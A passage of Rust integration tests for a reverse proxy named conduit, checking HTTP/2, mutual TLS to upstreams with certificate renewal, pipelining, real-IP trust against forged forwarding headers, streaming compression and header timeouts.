        "  proxy_protocol: { listeners: [\"127.0.0.1:18080\"], trusted: [10.0.0.0/8, \"192.0.2.7\"] }\n  h2c: true\n  tcp_keepalive: { idle: 30s }\n",
    );
    assert!(ok, "{err}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn h2c_and_tcp_keepalive() {
    let dir = test_dir("h2c");
    let (up, _) = echo_upstream();
    let (http_port, admin) = (free_port(), free_port());
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  h2c: true
  tcp_keepalive: {{ idle: 7s, interval: 3s, count: 4 }}
admin:
  listen: "127.0.0.1:{admin}"
sites:
  - id: a
    hosts: [a.test]
    upstream: http://127.0.0.1:{up}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let child = spawn(&cfg, &[], "stderr.log");
    let _p = Proxy {
        child,
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    // HTTP/1.1 keeps working on the same listener.
    assert_eq!(http(http_port, "a.test", "/one", &[]).status, 200);
    // HTTP/2 with prior knowledge.
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    let (status, body, version) = rt.block_on(async {
        let tcp = tokio::net::TcpStream::connect(("127.0.0.1", http_port))
            .await
            .unwrap();
        let (h2, conn) = h2::client::handshake(tcp).await.unwrap();
        tokio::spawn(async move {
            let _ = conn.await;
        });
        let mut h2 = h2.ready().await.unwrap();
        let req = http::Request::builder()
            .uri(format!("http://a.test:{http_port}/two"))
            .body(())
            .unwrap();
        let (resp, _) = h2.send_request(req, true).unwrap();
        let resp = resp.await.unwrap();
        let (parts, mut body) = resp.into_parts();
        let mut data = Vec::new();
        while let Some(chunk) = body.data().await {
            let chunk = chunk.unwrap();
            let _ = body.flow_control().release_capacity(chunk.len());
            data.extend_from_slice(&chunk);
        }
        (
            parts.status.as_u16(),
            String::from_utf8_lossy(&data).into_owned(),
            parts.version,
        )
    });
    assert_eq!((status, version), (200, http::Version::HTTP_2));
    assert!(body.starts_with("get /two http/1.1"), "{body}");

    // The accepted socket has keepalive with the configured timer.
    let mut hold = TcpStream::connect(("127.0.0.1", http_port)).unwrap();
    hold.write_all(b"GET / HTTP/1.1\r\nHost: a.test\r\n\r\n")
        .unwrap();
    let mut buf = [0u8; 512];
    let _ = hold.read(&mut buf).unwrap();
    let ss = Command::new("ss")
        .args([
            "-tnoH",
            "state",
            "established",
            &format!("( sport = :{http_port} )"),
        ])
        .output()
        .unwrap();
    let ss = String::from_utf8_lossy(&ss.stdout);
    assert!(ss.contains("timer:(keepalive,"), "{ss}");
    drop(hold);
}

/// An HTTP/2 client may end a request body with an empty DATA frame carrying END_STREAM after
/// the last bytes (browsers do for fetch bodies). It only ends the body: with a Content-Length
/// it was a WARN line per request ("Upstream body is already finished", about 560 an hour in
/// production), and on a chunked body it wrote the last chunk twice, so the upstream saw a
/// stray "0\r\n\r\n" and its connection could not be reused.
#[test]
fn h2_empty_end_of_body_is_not_a_warning() {
    let dir = test_dir("h2-empty-end");
    let (up, accepted) = echo_upstream();
    let http_port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server:
  threads: 1
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  h2c: true
sites:
  - id: a
    hosts: [a.test]
    upstream: http://127.0.0.1:{up}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let child = spawn(&cfg, &[], "stderr.log");
    let _p = Proxy {
        child,
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    let answers = rt.block_on(async {
        let tcp = tokio::net::TcpStream::connect(("127.0.0.1", http_port))
            .await
            .unwrap();
        let (h2, conn) = h2::client::handshake(tcp).await.unwrap();
        tokio::spawn(async move {
            let _ = conn.await;
        });
        let mut answers = Vec::new();
        // With a length, then without one (chunked to the upstream), alternating, so each
        // request after the first reuses the upstream connection of the one before.
        for i in 0..4 {
            let mut h2 = h2.clone().ready().await.unwrap();
            let mut req = http::Request::builder()
                .method("POST")
                .uri(format!("http://a.test:{http_port}/post{i}"));
            if i % 2 == 0 {
                req = req.header("content-length", "5");
            }
            let req = req.body(()).unwrap();
            let (resp, mut send) = h2.send_request(req, false).unwrap();
            send.send_data(bytes::Bytes::from_static(b"hello"), false)
                .unwrap();
            // Let the body reach the upstream on its own before the empty end.
            tokio::time::sleep(Duration::from_millis(100)).await;
            send.send_data(bytes::Bytes::new(), true).unwrap();
            let resp = resp.await.unwrap();
            let (parts, mut body) = resp.into_parts();
            let mut data = Vec::new();
            while let Some(chunk) = body.data().await {
                let chunk = chunk.unwrap();
                let _ = body.flow_control().release_capacity(chunk.len());
                data.extend_from_slice(&chunk);
            }
            answers.push((
                parts.status.as_u16(),
                String::from_utf8_lossy(&data).into_owned(),
            ));
            // Time for the upstream connection to return to the pool.
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
        answers
    });
    for (i, (status, body)) in answers.iter().enumerate() {
        assert_eq!(*status, 200, "{body}");
        assert!(
            body.starts_with(&format!("post /post{i} http/1.1")),
            "{body}"
        );
        assert!(body.ends_with("hello"), "{body}");
    }
    let log = std::fs::read_to_string(dir.join("stderr.log")).unwrap();
    assert!(!log.contains("already finished"), "{log}");
    assert_eq!(
        accepted.load(Ordering::SeqCst),
        1,
        "the upstream connection was not reused"
    );
}

/// An HTTPS backend that requires a client certificate from `client_ca` and answers every
/// request with the common name of the certificate it was shown (`cn=<name>`).
fn mtls_backend(cert: &(X509, PKey<Private>), client_ca: &X509) -> u16 {
    use openssl::ssl::SslAcceptor;
    let mut a = SslAcceptor::mozilla_intermediate_v5(SslMethod::tls_server()).unwrap();
    a.set_certificate(&cert.0).unwrap();
    a.set_private_key(&cert.1).unwrap();
    a.cert_store_mut().add_cert(client_ca.clone()).unwrap();
    a.set_verify(SslVerifyMode::PEER | SslVerifyMode::FAIL_IF_NO_PEER_CERT);
    let a = Arc::new(a.build());
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for tcp in listener.incoming().flatten() {
            let a = a.clone();
            thread::spawn(move || {
                let Ok(mut s) = a.accept(tcp) else { return };
                let cn = s
                    .ssl()
                    .peer_certificate()
                    .and_then(|c| {
                        c.subject_name()
                            .entries_by_nid(Nid::COMMONNAME)
                            .next()
                            .and_then(|e| e.data().to_string().ok())
                    })
                    .unwrap_or_default();
                let mut head = Vec::new();
                let mut b = [0u8; 1];
                loop {
                    head.clear();
                    while !head.ends_with(b"\r\n\r\n") {
                        match s.read(&mut b) {
                            Ok(1) => head.push(b[0]),
                            _ => return,
                        }
                    }
                    let body = format!("cn={cn}");
                    let r = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{body}",
                        body.len()
                    );
                    if s.write_all(r.as_bytes()).is_err() {
                        return;
                    }
                }
            });
        }
    });
    port
}

#[test]
fn upstream_mutual_tls_with_a_private_ca_and_renewal() {
    let dir = test_dir("upmtls");
    let backend_ca = Ca::new("Backends CA");
    let client_ca = Ca::new("Edge clients CA");
    let other_ca = Ca::new("Someone else");
    let server = backend_ca.issue_named("backend", &["backend.test"], false);
    let up = mtls_backend(&server, &client_ca.cert);
    let pem = |name: &str, bytes: Vec<u8>| {
        let p = dir.join(name);
        std::fs::write(&p, bytes).unwrap();
        p.display().to_string()
    };
    let ca = pem("backends-ca.pem", backend_ca.cert.to_pem().unwrap());
    let wrong_ca = pem("other-ca.pem", other_ca.cert.to_pem().unwrap());
    let write_client = |cn: &str| {
        let (c, k) = client_ca.issue_named(cn, &[], true);
        // Replaced in place, as cert-manager or a renewal job does: key first, then cert.
        let key = pem("edge.key.tmp", k.private_key_to_pem_pkcs8().unwrap());
        let cert = pem("edge.pem.tmp", c.to_pem().unwrap());
        std::fs::rename(&key, dir.join("edge.key")).unwrap();
        std::fs::rename(&cert, dir.join("edge.pem")).unwrap();
    };
    write_client("edge-1");
    let (http_port, admin) = (free_port(), free_port());
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  watch_interval: 300ms
upstreams:
  secure:
    backends: [https://127.0.0.1:{up}]
    sni: backend.test
    ca: {ca}
    client_cert: {d}/edge.pem
    client_key: {d}/edge.key
    health_check: {{ path: /health, interval: 300ms, timeout: 1s, rise: 1, fall: 1 }}
  nocert:
    backends: [https://127.0.0.1:{up}]
    sni: backend.test
    ca: {ca}
  wrongca:
    backends: [https://127.0.0.1:{up}]
    sni: backend.test
    ca: {wrong_ca}
    client_cert: {d}/edge.pem
    client_key: {d}/edge.key
sites:
  - {{ id: secure, hosts: [secure.test], upstream: secure }}
  - {{ id: nocert, hosts: [nocert.test], upstream: nocert }}
  - {{ id: wrongca, hosts: [wrongca.test], upstream: wrongca }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let child = spawn(&cfg, &[], "stderr.log");
    let _p = Proxy {
        child,
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let r = http(http_port, "secure.test", "/", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "cn=edge-1"), "{r:?}");
    // The backend refuses a handshake without a client certificate; one whose certificate
    // the configured CA did not sign is refused by conduit.
    assert_eq!(http(http_port, "nocert.test", "/", &[]).status, 502);
    assert_eq!(http(http_port, "wrongca.test", "/", &[]).status, 502);
    // Health probes present the certificate too.
    wait_until(
        "the probe through mutual TLS",
        Duration::from_secs(10),
        || backend_state(admin, "secure", &format!("127.0.0.1:{up}"))["healthy"] == true,
    );

    // A renewed certificate is used without a restart, and the pool keeps its state.
    write_client("edge-2");
    wait_until(
        "the renewed client certificate",
        Duration::from_secs(10),
        || http(http_port, "secure.test", "/", &[]).body == "cn=edge-2",
    );
    let log = std::fs::read_to_string(dir.join("stderr.log")).unwrap();
    assert!(log.contains("upstream secure: client certificate"), "{log}");
    // A key that does not match the certificate is refused, and the running one stays.
    let (_, other_key) = client_ca.issue_named("edge-3", &[], true);
    pem("edge.key", other_key.private_key_to_pem_pkcs8().unwrap());
    wait_until("the refused reload", Duration::from_secs(10), || {
        std::fs::read_to_string(dir.join("stderr.log"))
            .unwrap()
            .contains("does not match client_cert")
    });
    let r = http(http_port, "secure.test", "/", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "cn=edge-2"));

    // A reload that fails for another reason does not switch certificates either: a valid
    // edge-3 pair while the file has an error elsewhere keeps edge-2 until the file is fixed.
    let good = std::fs::read_to_string(&cfg).unwrap();
    let broken = good.replace(
        "sites:\n",
        "sites:\n  - { id: broken, hosts: [broken.test], upstream: nowhere }\n",
    );
    std::fs::write(&cfg, &broken).unwrap();
    write_client("edge-3");
    wait_until("the failed reload", Duration::from_secs(10), || {
        std::fs::read_to_string(dir.join("stderr.log"))
            .unwrap()
            .contains("unknown upstream")
    });
    for _ in 0..5 {
        let r = http(http_port, "secure.test", "/", &[]);
        assert_eq!((r.status, r.body.as_str()), (200, "cn=edge-2"));
        thread::sleep(Duration::from_millis(100));
    }
    std::fs::write(&cfg, &good).unwrap();
    wait_until("edge-3 after the fix", Duration::from_secs(10), || {
        http(http_port, "secure.test", "/", &[]).body == "cn=edge-3"
    });
}

#[test]
fn http1_pipelining_is_opt_in() {
    let (up, _) = echo_upstream();
    // GET, a POST with a length, a chunked POST and a GET, sent before reading anything.
    let pipeline = "GET /a HTTP/1.1\r\nHost: a.test\r\n\r\n\
         POST /b HTTP/1.1\r\nHost: a.test\r\nContent-Length: 5\r\n\r\nhello\
         POST /c HTTP/1.1\r\nHost: a.test\r\nTransfer-Encoding: chunked\r\n\r\n3\r\nabc\r\n0\r\n\r\n\
         GET /d HTTP/1.1\r\nHost: a.test\r\nConnection: close\r\n\r\n";
    for pipelining in [true, false] {
        let dir = test_dir(&format!("pipelining-{pipelining}"));
        let port = free_port();
        let cfg = dir.join("conduit.yaml");
        std::fs::write(
            &cfg,
            format!(
                "server:\n  threads: 1\n  shutdown_grace: 1s\n  pid_file: {d}/conduit.pid\n  upgrade_sock: {d}/upgrade.sock\n\
                 listen:\n  http: [\"127.0.0.1:{port}\"]\n  http1_pipelining: {pipelining}\n\
                 sites:\n  - {{ id: a, hosts: [a.test], upstream: \"http://127.0.0.1:{up}\" }}\n",
                d = dir.display()
            ),
        )
        .unwrap();
        let child = spawn(&cfg, &[], "stderr.log");
        let _p = Proxy {
            child,
            dir: dir.clone(),
        };
        wait_for_port(port);
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        s.write_all(pipeline.as_bytes()).unwrap();
        let out = String::from_utf8_lossy(&read_all(&mut s)).into_owned();
        let answered: Vec<usize> = ["get /a ", "post /b ", "post /c ", "get /d "]
            .iter()
            .filter_map(|r| out.find(r))
            .collect();
        if pipelining {
            assert_eq!(out.matches("HTTP/1.1 200").count(), 4, "{out}");
            assert_eq!(answered.len(), 4, "{out}");
            assert!(answered.windows(2).all(|w| w[0] < w[1]), "in order: {out}");
            assert!(out.contains("hello"), "{out}");
            assert!(out.contains("abc"), "the chunked body: {out}");
        } else {
            // RFC 9112 9.3.2: the first is answered, then the connection closes.
            assert_eq!(out.matches("HTTP/1.1 200").count(), 1, "{out}");
            assert!(out.contains("get /a "), "{out}");
        }
    }
}

#[test]
fn real_ip_per_site_and_conditional_headers() {
    let (up, _) = echo_upstream();
    let dir = test_dir("realip-site");
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["0.0.0.0:{port}"] }}
access_log: {{ path: {d}/access.log }}
real_ip: {{ trusted: [127.0.0.1/32] }}
sites:
  - {{ id: open, hosts: [open.test], upstream: "http://127.0.0.1:{up}" }}
  - {{ id: direct, hosts: [direct.test], upstream: "http://127.0.0.1:{up}", real_ip: false }}
  - id: own
    hosts: [own.test]
    upstream: "http://127.0.0.1:{up}"
    real_ip: {{ trusted: [127.0.0.2/32], header: X-Forwarded-For }}
  - id: hdr
    hosts: [hdr.test]
    upstream: "http://127.0.0.1:{up}"
    plugins:
      - rules:
          - {{ match: {{ path: {{ prefix: /m/closed }} }}, action: {{ deny: 403 }} }}
      - headers:
          match: {{ path: {{ prefix: /m }} }}
          request: {{ set: {{ X-Up: "1" }} }}
          response: {{ set: {{ X-M: "1" }} }}
      - headers:
          response: {{ set: {{ X-All: "1" }} }}
  - id: secure
    hosts: [secure.test]
    upstream: "http://127.0.0.1:{up}"
    force_https: true
    plugins:
      - headers: {{ match: {{ path: {{ prefix: /m }} }}, response: {{ set: {{ X-M: "1" }} }} }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    let forged = [
        ("X-Real-IP", "203.0.113.9"),
        ("X-Forwarded-For", "203.0.113.9"),
        ("X-Forwarded-Proto", "https"),
    ];
    let from = |source: &str, host: &str, path: &str| {
        let raw = request(path, host, &forged);
        parse(&exchange_from(port, Some(source), raw.as_bytes()))
    };

    // open: the top-level real_ip believes 127.0.0.1, its client address and scheme.
    let r = from("127.0.0.1", "open.test", "/");
    assert!(r.body.contains("x-real-ip: 203.0.113.9\r\n"), "{}", r.body);
    assert!(
        r.body.contains("x-forwarded-proto: https\r\n"),
        "{}",
        r.body
    );
    // direct: real_ip: false believes nobody, not even the top-level proxies.
    let r = from("127.0.0.1", "direct.test", "/");
    assert!(r.body.contains("x-real-ip: 127.0.0.1\r\n"), "{}", r.body);
    assert!(r.body.contains("x-forwarded-proto: http\r\n"), "{}", r.body);
    // own: its list replaces the top-level one, and it reads X-Forwarded-For.
    let r = from("127.0.0.1", "own.test", "/");
    assert!(r.body.contains("x-real-ip: 127.0.0.1\r\n"), "{}", r.body);
    let r = from("127.0.0.2", "own.test", "/");
    assert!(r.body.contains("x-real-ip: 203.0.113.9\r\n"), "{}", r.body);
    // The access log records the same addresses.
    let clients = || -> Vec<(String, String)> {
        std::fs::read_to_string(dir.join("access.log"))
            .unwrap_or_default()
            .lines()
            .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
            .map(|v| {
                (
                    v["site"].as_str().unwrap_or("").to_string(),
                    v["client"].as_str().unwrap_or("").to_string(),
                )
            })
            .collect()
    };
    wait_until("the access log", Duration::from_secs(5), || {
        clients().len() >= 4
    });
    let c = clients();
    for want in [
        ("open", "203.0.113.9"),
        ("direct", "127.0.0.1"),
        ("own", "127.0.0.1"),
        ("own", "203.0.113.9"),
    ] {
        assert!(
            c.contains(&(want.0.to_string(), want.1.to_string())),
            "{want:?} in {c:?}"
        );
    }

    // headers with match: requests that match get both changes; the others neither.
    let r = http(port, "hdr.test", "/m/x", &[]);
    assert_eq!(
        (r.status, r.header("x-m"), r.header("x-all")),
        (200, Some("1"), Some("1"))
    );
    assert!(r.body.contains("x-up: 1\r\n"), "{}", r.body);
    let r = http(port, "hdr.test", "/other", &[]);
    assert_eq!(
        (r.status, r.header("x-m"), r.header("x-all")),
        (200, None, Some("1"))
    );
    assert!(!r.body.contains("x-up:"), "{}", r.body);
    // A local answer from an earlier plugin still gets a later matching plugin's headers.
    let r = http(port, "hdr.test", "/m/closed", &[]);
    assert_eq!(
        (r.status, r.header("x-m"), r.header("x-all")),
        (403, Some("1"), Some("1"))
    );
    // A path that cannot be read is answered 400 with the unconditional changes only.
    let r = http(port, "hdr.test", "/m%zz", &[]);
    assert_eq!(
        (r.status, r.header("x-m"), r.header("x-all")),
        (400, None, Some("1"))
    );
    // Judged before force_https, so its redirect gets the headers of a matching request.
    let r = http(port, "secure.test", "/m/a", &[]);
    assert_eq!((r.status, r.header("x-m")), (301, Some("1")));
    let r = http(port, "secure.test", "/b", &[]);
    assert_eq!((r.status, r.header("x-m")), (301, None));
}

/// Decodes the complete chunks of a chunked body received so far.
fn dechunk_partial(mut raw: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    while let Some(eol) = raw.windows(2).position(|w| w == b"\r\n") {
        let size = std::str::from_utf8(&raw[..eol])
            .ok()
            .and_then(|s| usize::from_str_radix(s.split(';').next().unwrap().trim(), 16).ok());
        let Some(size) = size else { break };
        if size == 0 || raw.len() < eol + 2 + size + 2 {
            break;
        }
        out.extend_from_slice(&raw[eol + 2..eol + 2 + size]);
        raw = &raw[eol + 2 + size + 2..];
    }
    out
}

#[test]
fn compression_does_not_hold_a_stream() {
    // The upstream sends the first piece of a chunked response, then waits until the test has
    // checked what reached the client before it sends the rest.
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let up = listener.local_addr().unwrap().port();
    let (release, released) = std::sync::mpsc::channel::<()>();
    let released = Arc::new(Mutex::new(released));
    thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { continue };
            let released = released.clone();
            thread::spawn(move || {
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut line = String::new();
                reader.read_line(&mut line).unwrap();
                let path = line.split(' ').nth(1).unwrap_or("/").to_string();
                loop {
                    let mut h = String::new();
                    if reader.read_line(&mut h).unwrap() == 0 || h == "\r\n" {
                        break;
                    }
                }
                let (ct, first, rest) = if path == "/events" {
                    (
                        "text/event-stream",
                        "event: message\ndata: one\n\n",
                        "data: two\n\n",
                    )
                } else {
                    (
                        "text/html",
                        "<p>first part of the page</p>\n",
                        "<p>the rest</p>\n",
                    )
                };
                let chunk = |s: &str| format!("{:x}\r\n{s}\r\n", s.len());
                let head = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: {ct}\r\nTransfer-Encoding: chunked\r\n\r\n"
                );
                stream.write_all(head.as_bytes()).unwrap();
                stream.write_all(chunk(first).as_bytes()).unwrap();
                stream.flush().unwrap();
                let _ = released
                    .lock()
                    .unwrap()
                    .recv_timeout(Duration::from_secs(10));
                let _ = stream.write_all(format!("{}0\r\n\r\n", chunk(rest)).as_bytes());
            });
        }
    });

    let dir = test_dir("compression-stream");
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["127.0.0.1:{port}"] }}
access_log: {{ path: {d}/access.log }}
sites:
  - {{ id: s, hosts: [s.test], upstream: "http://127.0.0.1:{up}", read_timeout: 30s }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);

    // Reads until `done` holds for the body received so far, or 5 s pass.
    let first_part = |path: &str, enc: &str, done: &dyn Fn(&str, &[u8]) -> bool| {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_millis(200)))
            .unwrap();
        let req = format!("GET {path} HTTP/1.1\r\nHost: s.test\r\nAccept-Encoding: {enc}\r\n\r\n");
        s.write_all(req.as_bytes()).unwrap();
        let (mut raw, mut buf, start) = (Vec::new(), [0u8; 4096], Instant::now());
        loop {
            match s.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => raw.extend_from_slice(&buf[..n]),
                Err(_) => {}
            }
            if let Some(end) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                let head = String::from_utf8_lossy(&raw[..end]).to_ascii_lowercase();
                if done(&head, &dechunk_partial(&raw[end + 4..])) {
                    return (head, true);
                }
            }
            if start.elapsed() > Duration::from_secs(5) {
                let head = String::from_utf8_lossy(&raw).to_ascii_lowercase();
                return (head, false);
            }
        }
        (String::from_utf8_lossy(&raw).to_ascii_lowercase(), false)
    };
    let gunzip = |body: &[u8]| {
        let mut d = flate2::write::GzDecoder::new(Vec::new());
        d.write_all(body).unwrap();
        d.flush().unwrap();
        String::from_utf8_lossy(d.get_ref()).into_owned()
    };

    // A compressed page: its first part arrives, decodable, while the upstream holds the rest.
    for enc in ["gzip", "br", "zstd"] {
        let (head, ok) = first_part("/page", enc, &|head, body| {
            let plain = match enc {
                "gzip" => gunzip(body),
                "br" => {
                    let mut out = Vec::new();
                    let mut r = brotli::Decompressor::new(body, 4096);
                    let _ = r.read_to_end(&mut out);
                    String::from_utf8_lossy(&out).into_owned()
                }
                _ => {
                    let mut d = zstd::stream::write::Decoder::new(Vec::new()).unwrap();
                    let _ = d.write_all(body);
                    let _ = d.flush();
                    String::from_utf8_lossy(d.get_ref()).into_owned()
                }
            };
            head.contains(&format!("content-encoding: {enc}"))
                && plain.contains("first part of the page")
        });
        assert!(
            ok,
            "{enc}: the first part did not arrive while the stream was open: {head}"
        );
        release.send(()).unwrap();
    }

    // Server-Sent Events are never compressed, and each event arrives as it is sent.
    let (head, ok) = first_part("/events", "gzip, br, zstd", &|head, body| {
        !head.contains("content-encoding") && body == b"event: message\ndata: one\n\n"
    });
    assert!(ok, "the first event did not arrive uncompressed: {head}");
    release.send(()).unwrap();
}

#[test]
fn forwarded_for_append_or_replace() {
    let (up, _) = echo_upstream();
    let dir = test_dir("forwarded-for");
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["0.0.0.0:{port}"] }}
access_log: {{ path: {d}/access.log }}
real_ip: {{ trusted: [127.0.0.2/32], header: X-Forwarded-For }}
defaults: {{ forwarded_for: replace }}
sites:
  - {{ id: rep, hosts: [rep.test], upstream: "http://127.0.0.1:{up}" }}
  - {{ id: app, hosts: [app.test], upstream: "http://127.0.0.1:{up}", forwarded_for: append }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    let xff = |source: &str, host: &str| {
        let raw = request("/", host, &[("X-Forwarded-For", "203.0.113.9")]);
        let r = parse(&exchange_from(port, Some(source), raw.as_bytes()));
        r.body
            .lines()
            .filter_map(|l| l.strip_prefix("x-forwarded-for: "))
            .map(str::to_owned)
            .collect::<Vec<_>>()
    };
    // A client writing its own entry: replace sends only its real address, append keeps the
    // forged entry in front, as nginx's $proxy_add_x_forwarded_for does.
    assert_eq!(xff("127.0.0.1", "rep.test"), ["127.0.0.1"]);
    assert_eq!(xff("127.0.0.1", "app.test"), ["203.0.113.9, 127.0.0.1"]);
    // Through a trusted proxy the real client is the address that proxy named.
    assert_eq!(xff("127.0.0.2", "rep.test"), ["203.0.113.9"]);
    assert_eq!(xff("127.0.0.2", "app.test"), ["203.0.113.9, 203.0.113.9"]);
}

#[test]
fn client_header_timeout_closes_slow_headers() {
    let (up, _) = echo_upstream();
    let dir = test_dir("header-timeout");
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock, client_header_timeout: 1s }}
listen: {{ http: ["127.0.0.1:{port}"] }}
access_log: {{ path: {d}/access.log }}
sites:
  - {{ id: s, hosts: [s.test], upstream: "http://127.0.0.1:{up}" }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    // Seconds until conduit closes a connection that sends `sent` (and then nothing).
    let closed_after = |sent: &[u8]| {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        s.write_all(sent).unwrap();
        let start = Instant::now();
        let mut buf = [0u8; 256];
        let n = s.read(&mut buf).unwrap_or(0);
        (start.elapsed(), n)
    };
    // No request at all, and a header that never ends: both closed after about 1 s, unanswered.
    for sent in [&b""[..], b"GET / HTTP/1.1\r\nHost: s.test\r\nX-Slow: a"] {
        let (t, n) = closed_after(sent);
        assert!(
            t >= Duration::from_millis(900) && t < Duration::from_secs(3),
            "{t:?} on port {port}, {n} bytes"
        );
        assert_eq!(n, 0);
    }
    // A header trickling in faster than the timeout per piece, slower in all: closed too.
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let start = Instant::now();
    for piece in [
        &b"GET / HTTP/1.1\r\n"[..],
        b"Host: s.test\r\n",
        b"X-A: b\r\n",
        b"X-B: c\r\n",
    ] {
        if s.write_all(piece).is_err() {
            break;
        }
        thread::sleep(Duration::from_millis(400));
    }
    let mut buf = [0u8; 256];
    assert_eq!(s.read(&mut buf).unwrap_or(0), 0);
    assert!(start.elapsed() < Duration::from_secs(3));
    // A quick header and a slow body: the body is not bound by the header timeout.
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(b"POST /slow-body HTTP/1.1\r\nHost: s.test\r\nContent-Length: 4\r\nConnection: close\r\n\r\nab")
        .unwrap();
    thread::sleep(Duration::from_millis(1600));
    s.write_all(b"cd").unwrap();
    let r = parse(&read_all(&mut s));
    assert_eq!(r.status, 200, "{}", r.body);
}

#[test]
fn status_444_closes_without_an_answer() {
    let (up, _) = echo_upstream();
    let dir = test_dir("close-444");
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ threads: 1, shutdown_grace: 1s, pid_file: {d}/conduit.pid, upgrade_sock: {d}/upgrade.sock }}
listen: {{ http: ["127.0.0.1:{port}"], h2c: true }}
access_log: {{ path: {d}/access.log }}
default_site: {{ close: true }}
sites:
  - id: s
    hosts: [s.test]
    upstream: "http://127.0.0.1:{up}"
    plugins:
      - rules:
          - {{ match: {{ path: {{ prefix: /wp-login.php }} }}, action: {{ deny: 444 }} }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _p = Proxy {
        child: spawn(&cfg, &[], "stderr.log"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    // HTTP/1: the connection closes and not one byte comes back, for a refused path and for
    // a host no site serves; a pipelined second request is not answered either.
    for (host, path) in [("s.test", "/wp-login.php"), ("nobody.test", "/")] {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        let req = request(path, host, &[]);
        s.write_all(format!("{req}{req}").as_bytes()).unwrap();
        assert_eq!(read_all(&mut s), b"", "{host}{path}");
    }
    assert_eq!(http(port, "s.test", "/ok", &[]).status, 200);

    // HTTP/2: the stream is reset, and the connection serves the next request.
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    let (refused, next) = rt.block_on(async {
        let tcp = tokio::net::TcpStream::connect(("127.0.0.1", port))
            .await
            .unwrap();
        let (h2, conn) = h2::client::handshake(tcp).await.unwrap();
        tokio::spawn(async move {
            let _ = conn.await;
        });
        let mut h2 = h2.ready().await.unwrap();
        let get = |path: &str| {
            http::Request::builder()
                .uri(format!("http://s.test:{port}{path}"))
